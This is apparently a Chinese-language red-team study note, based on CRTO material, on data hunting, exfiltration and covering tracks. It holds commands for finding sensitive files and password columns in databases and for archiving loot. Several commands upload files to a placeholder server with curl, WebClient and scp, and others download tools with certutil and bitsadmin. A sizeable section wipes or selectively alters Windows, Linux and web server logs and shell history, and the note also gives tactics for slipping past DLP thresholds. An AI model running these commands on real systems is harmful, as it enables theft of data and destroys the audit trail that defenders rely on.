# 09 - 收集与渗出 (Collection & Exfiltration)

> 来源: CRTO I Ch27 (Data Hunting & Exfiltration), 个人笔记/痕迹清除.md

---

## 数据发现 (Data Hunting)

### 概述

组织将数据存储在多种位置:
- 文件共享 (File Shares)
- 数据库 (MS SQL, MySQL, Oracle)
- SharePoint
- 内部网站
- 云端存储

**重要原则**: 证明"访问"而非实际"窃取"数据。在受监管环境中尤其如此:
- 建议客户创建虚拟数据仓库进行渗出演练
- 或证明对真实数据的访问，但使用虚拟数据进行渗出测试

---

## 文件共享搜索

### Find-DomainShare

```
beacon> powershell Find-DomainShare
```

- 搜索域中所有计算机共享
- `-CheckShareAccess` 参数仅显示当前用户有读取权限的共享

### Find-InterestingDomainShareFile

```
beacon> powershell Find-InterestingDomainShareFile -Include *.doc*, *.xls*, *.csv, *.ppt*
```

- 搜索每个共享中匹配指定模式的文件
- 返回敏感文档路径、所有者、最后修改时间

### 文件搜索命令速查

```powershell
# 搜索所有磁盘中的配置文件
Get-ChildItem -Path C:\ -Include *.kdbx,*.config,*.ini -File -Recurse -ErrorAction SilentlyContinue

# 搜索备份文件
Get-ChildItem -Path C:\ -Include *backup* -File -Recurse -ErrorAction SilentlyContinue

# 搜索 .git 目录
Get-ChildItem -Path C:\ -Filter .git -Recurse -Force -Directory -ErrorAction SilentlyContinue

# 搜索非系统目录
Get-ChildItem -Path C:\ -Directory | Where-Object { $_.Name -notin @("Windows", "Program Files", "Program Files (x86)", "Users") } | Select-Object -ExpandProperty Name
```

---

## 数据库数据发现

### PowerUpSQL

```
# 搜索包含特定关键字的列
$Targets | Where-Object { $_.Status -eq "Accessible" } | Get-SQLColumnSampleData -SampleSize 5 | select instance, database, column, sample | ft -auto

# 通过链接服务器查询
beacon> powershell Get-SQLQuery -Instance "sql-2.dev.cyberbotic.io,1433" -Query "select * from openquery(\"sql-1.cyberbotic.io\", 'select * from master.information_schema.tables')"
```

### 数据库信息架构查询

```sql
-- MySQL: 查找包含密码相关字段的表
SELECT DISTINCT CONCAT(table_schema, '.', table_name)
FROM information_schema.columns
WHERE column_name LIKE '%pass%'
  AND table_schema NOT IN ('mysql','sys','information_schema');

-- MSSQL: 查询用户数据
SELECT * FROM <db>.dbo.<table>;

-- 获取数据量统计
SELECT CONCAT(table_schema, '.', table_name), table_rows
FROM information_schema.tables
WHERE table_schema NOT IN ('mysql','sys','information_schema')
ORDER BY table_rows DESC;
```

---

## 数据渗出 (Exfiltration)

### 数据传输 — 压缩打包

```powershell
# tar 打包 (Win10+ 自带)
tar -czf tmp.tar.gz -T filelist.txt

# tar 排除目录
tar -czf tmp.tar.gz --exclude=log /tmp /root

# rar 打包 (静默模式)
rar.exe a -inul -r c:\programdata\tmp.rar c:\src\*.pdf c:\src\*.doc

# rar 设置密码
rar.exe a -inul -r c:\programdata\tmp.rar c:\src\ -hpPassword1

# 7z 打包
c:\progra~1\7-zip\7z.exe a c:\programdata\out.zip c:\users\administrator\desktop
```

### 数据传输 — 文件上传

```bash
# curl POST 上传
curl -F 'file=@<FILE>' http://<server>:8080/

# Windows 10+ 自带 curl
curl -F 'file=@C:\programdata\result.out' http://<server>:8080/

# PowerShell WebClient 上传
(New-Object System.Net.WebClient).UploadFile('http://<server>/', '.\result.out')

# SCP
scp file.tar.gz user@<server>:/tmp/

# SMB 复制
copy file.zip \\<server>\share\
```

### 数据渗出 — HTTP/HTTPS

- 通过 C2 通道分片传输数据
- 使用 Beacon 的 download 命令: `download <file_path>`
- 大文件自动分片 (每片 ~1MB)
- 可配合反向端口转发使用

### 数据渗出 — DNS 隧道

- 使用 DNS Beacon 的低带宽通道
- 适合通过严格出站过滤的环境
- 速率极慢，仅适合小数据量
- Cobalt Strike DNS Beacon 自动处理

### 接收服务器 (Python)

```python
import http.server
import socketserver

PORT = 8080

class CustomHandler(http.server.SimpleHTTPRequestHandler):
    def do_POST(self):
        # 处理文件上传
        content_length = int(self.headers['Content-Length'])
        # ... 保存文件逻辑
        self.send_response(200)
        self.end_headers()

with socketserver.TCPServer(("0.0.0.0", PORT), CustomHandler) as httpd:
    httpd.serve_forever()
```

---

## 痕迹清除

> 来源: 个人笔记/痕迹清除.md

### Windows 痕迹清除

#### 日志文件位置
```
安全日志:   %systemroot%\system32\config\SecEvent.EVT
系统日志:   %systemroot%\system32\config\sysEvent.EVT
应用日志:   %systemroot%\system32\config\appEvent.EVT
DNS日志:    %systemroot%\system32\config\
FTP日志:    %systemroot%\system32\logfiles\msftpsvcl\
WWW日志:    %systemroot%\system32\logfiles\w3svcl\

用户痕迹:
C:\Users\<user>\AppData\Local\Microsoft\Windows\History    # 最近访问
C:\Users\<user>\AppData\Roaming\Microsoft\Windows\Recent   # 最近文件
C:\Users\<user>\Documents                                    # 我的文档
```

#### 图形界面清除
```
运行 → eventvwr → 右键清除日志
```

#### Metasploit 清除
```
run event_manager -i         # 查看日志信息
run event_manager -c system  # 清除指定日志
run event_manager -c         # 删除所有日志
```

#### Cobalt Strike 插件 (EventLogMaster)
```
会话右键 → EventLogMaster → Clean → 选择需删除的日志
```

---

### Linux 痕迹清除

#### 不记录当前会话历史
```bash
unset HISTORY HISTFILE HISTSAVE HISTZONE HISTORY HISTLOG
export HISTFILE=/dev/null
export HISTSIZE=0
export HISTFILESIZE=0
```

#### 暴力清除所有日志
```bash
rm -rf /var/log/* ~/.bash_history
history -c
```

#### 选择性清除
```bash
echo >/var/log/btmp         # 清除登录失败日志
echo >/var/log/lastlog      # 清除最后一次登录时间
echo >/var/log/wtmp         # 清除用户登录日志 (对应 last)
echo >/var/log/utmp         # 清除已登录用户 (对应 w)
cat /dev/null >/var/log/message  # 清除错误日志
cat /dev/null >/var/log/secure   # 清除安全日志
rm -f ~/.bash_history
history -c
```

#### 精确修改 (logtamper)
```bash
# 躲避管理员 w 查看
python logtamper.py -m 1 -u <user> -i <IP>

# 清除指定 IP 的登录日志
python logtamper.py -m 2 -u <user> -i <IP>

# 修改上次登录时间地点
python logtamper.py -m 3 -u <user> -i <IP> -t tty1 -d 2014:05:28:10:11:12
```

---

### Web 痕迹清除

#### Apache 日志
```bash
# 查找日志
find / -name *access*.log

# 删除指定 IP 的行
sed -i '/10.211.55.2/d' access.log

# 替换 IP
sed -i 's/10.211.55.2/127.0.0.1/' access.log
```

#### IIS 日志
```cmd
CleanIISLog.exe c:\inetpub\logs\LogFiles\w3SVC1\u_ex200211.log 192.188.1.105
```

---

## 文件传输与下载

### 下载到目标

```powershell
# PowerShell Invoke-WebRequest
iwr -Uri http://<server>/tool.exe -OutFile tool.exe

# certutil
certutil -urlcache -split -f http://<server>/tool.exe tool.exe

# BitsAdmin
bitsadmin /transfer job /download /priority high http://<server>/tool.exe C:\programdata\tool.exe
```

### 文件打包命令

```
# rar 打包文件列表
rar.exe a -inul -r c:\programdata\tmp.rar @c:\programdata\filelist.txt

# 7z 解压
c:\progra~1\7-zip\7z.exe x C:\programdata\save.zip -oC:\users\administrator\desktop

# Windows 自带压缩
makecab c:\perflogs\1.txt c:\perflogs\1.zip
# Windows 自带解压
expand c:\perflogs\1.zip c:\perflogs\1.txt
```

---

## 渗出策略

### 分段传输

- 大文件分片传输 (每片 < 1MB)
- 减少单次传输的可疑流量
- 利用正常通信协议 (HTTP/DNS/HTTPS) 混入

### 时间分散

- 在工作时间传输 (混入正常流量)
- 避免批量传输触发数据丢失防护 (DLP) 阈值
- 使用 Beacon sleep 控制传输速率

### 通道选择

| 通道 | 速度 | 隐蔽性 | 适用场景 |
|------|------|--------|----------|
| HTTP/S | 高 | 中 | 通用 |
| DNS | 低 | 高 | 严格出站过滤 |
| SMB | 高 | 中 | 内网横向 |
| 自定义 TCP | 高 | 低 | 无监控网络 |
| ICMP | 低 | 中 | 特定过滤绕过 |

---

## OPSEC 注意事项

1. **数据提取**: 只提取证明访问所需的样本数据，不提取完整数据集
2. **关联列**: 不要同时提取可相互关联的多个列 (如姓名+银行卡号同时)
3. **随机化**: 使用随机行而非顺序行
4. **痕迹清除**: 操作后清理临时文件、命令历史
5. **日志**: 日志清除本身也是可疑行为，考虑选择性清理
6. **DLP 阈值**: 注意组织的 DLP 策略和数据传输阈值
7. **虚拟数据**: 在评估规划阶段就建议使用虚拟数据仓库
8. **打包工具**: 尽量使用目标系统自带的打包工具 (tar, makecab)
